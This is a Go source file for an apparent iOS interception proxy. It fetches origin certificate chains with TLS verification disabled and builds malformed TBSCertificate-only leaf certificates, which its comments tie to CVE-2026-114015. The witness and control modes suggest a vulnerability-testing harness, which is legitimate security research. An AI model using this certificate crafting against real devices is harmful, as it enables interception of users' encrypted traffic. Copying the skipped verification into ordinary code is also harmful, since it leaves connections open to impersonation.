package iosproxy

import (
	"crypto/rand"
	"crypto/rsa"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"errors"
	"fmt"
	"math/big"
	"net"
	"strings"
	"sync"
	"time"
)

// WitnessIdentity is the per-process key and malformed (or control) leaf
// certificate used for the CVE-2026-114015 certificate chain.
type WitnessIdentity struct {
	cert    tls.Certificate
	leafDER []byte
}

// OriginChainCache caches real upstream certificate chains fetched over a
// direct TLS connection.
type OriginChainCache struct {
	mu      sync.Mutex
	ttl     time.Duration
	entries map[string]originChainEntry
}

type originChainEntry struct {
	fetched time.Time
	certs   [][]byte
}

// NewOriginChainCache returns a cache with the default 10 minute TTL.
func NewOriginChainCache() *OriginChainCache {
	return &OriginChainCache{
		ttl:     10 * time.Minute,
		entries: make(map[string]originChainEntry),
	}
}

// Get returns the cached or freshly fetched chain for host.
func (c *OriginChainCache) Get(host string) ([][]byte, error) {
	key := strings.ToLower(strings.TrimSpace(host))
	c.mu.Lock()
	if entry, ok := c.entries[key]; ok && time.Since(entry.fetched) < c.ttl {
		certs := cloneChains(entry.certs)
		c.mu.Unlock()
		return certs, nil
	}
	c.mu.Unlock()

	certs, err := fetchOriginChain(key)
	if err != nil {
		return nil, err
	}
	c.mu.Lock()
	c.entries[key] = originChainEntry{fetched: time.Now(), certs: cloneChains(certs)}
	c.mu.Unlock()
	return certs, nil
}

func cloneChains(src [][]byte) [][]byte {
	out := make([][]byte, len(src))
	for i, item := range src {
		out[i] = append([]byte(nil), item...)
	}
	return out
}

func fetchOriginChain(host string) ([][]byte, error) {
	dialer := &net.Dialer{Timeout: 10 * time.Second}
	conn, err := tls.DialWithDialer(dialer, "tcp", net.JoinHostPort(host, "443"), &tls.Config{
		ServerName:         host,
		InsecureSkipVerify: true,
		NextProtos:         []string{"http/1.1"},
	})
	if err != nil {
		return nil, err
	}
	defer conn.Close()
	peers := conn.ConnectionState().PeerCertificates
	if len(peers) == 0 {
		return nil, errors.New("origin returned no certificate chain")
	}
	chain := make([][]byte, len(peers))
	for i, cert := range peers {
		chain[i] = append([]byte(nil), cert.Raw...)
	}
	return chain, nil
}

// NewWitnessIdentity creates a fresh RSA key and leaf certificate. When
// control is false the leaf is compacted to the malformed TBSCertificate-only
// form required by CVE-2026-114015.
func NewWitnessIdentity(control bool) (WitnessIdentity, error) {
	key, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		return WitnessIdentity{}, err
	}
	now := time.Now()
	template := &x509.Certificate{
		SerialNumber:          big.NewInt(1),
		Subject:               pkix.Name{CommonName: "local-proxy.invalid"},
		NotBefore:             now.Add(-time.Hour),
		NotAfter:              now.Add(365 * 24 * time.Hour),
		KeyUsage:              x509.KeyUsageDigitalSignature | x509.KeyUsageKeyEncipherment,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		BasicConstraintsValid: true,
	}
	der, err := x509.CreateCertificate(rand.Reader, template, template, &key.PublicKey, key)
	if err != nil {
		return WitnessIdentity{}, fmt.Errorf("create witness certificate: %w", err)
	}
	leaf := append([]byte(nil), der...)
	if !control {
		leaf, err = compactTBSCertificate(der)
		if err != nil {
			return WitnessIdentity{}, err
		}
	}
	return WitnessIdentity{
		cert:    tls.Certificate{Certificate: [][]byte{leaf}, PrivateKey: key},
		leafDER: leaf,
	}, nil
}

// compactTBSCertificate keeps the encoded TBSCertificate as the sole value in
// the outer certificate SEQUENCE. The public key remains discoverable by TLS,
// while standard X.509 parsers reject the missing outer fields.
func compactTBSCertificate(certificateDER []byte) ([]byte, error) {
	outerTag, outerBody, outerFull, rest, err := splitDER(certificateDER)
	if err != nil || len(rest) != 0 || outerTag != 0x30 || len(outerFull) != len(certificateDER) {
		return nil, errors.New("invalid certificate DER envelope")
	}
	tbsTag, _, tbsFull, _, err := splitDER(outerBody)
	if err != nil || tbsTag != 0x30 {
		return nil, errors.New("certificate does not start with a TBSCertificate")
	}
	return wrapDER(0x30, tbsFull), nil
}

func splitDER(data []byte) (tag byte, body []byte, full []byte, rest []byte, err error) {
	if len(data) < 2 {
		return 0, nil, nil, nil, errors.New("truncated DER element")
	}
	tag = data[0]
	length := 0
	headerLen := 2
	switch first := data[1]; {
	case first < 0x80:
		length = int(first)
	case first == 0x80:
		return 0, nil, nil, nil, errors.New("indefinite DER length is not allowed")
	default:
		count := int(first & 0x7f)
		if count == 0 || count > 4 || len(data) < 2+count {
			return 0, nil, nil, nil, errors.New("invalid DER length")
		}
		for i := 0; i < count; i++ {
			length = length<<8 | int(data[2+i])
		}
		headerLen += count
	}
	if length < 0 || length > len(data)-headerLen {
		return 0, nil, nil, nil, errors.New("DER element exceeds input")
	}
	total := headerLen + length
	return tag, data[headerLen:total], data[:total], data[total:], nil
}

func wrapDER(tag byte, content []byte) []byte {
	length := len(content)
	out := make([]byte, 0, length+6)
	out = append(out, tag)
	switch {
	case length < 0x80:
		out = append(out, byte(length))
	case length <= 0xff:
		out = append(out, 0x81, byte(length))
	case length <= 0xffff:
		out = append(out, 0x82, byte(length>>8), byte(length))
	default:
		out = append(out, 0x83, byte(length>>16), byte(length>>8), byte(length))
	}
	out = append(out, content...)
	return out
}
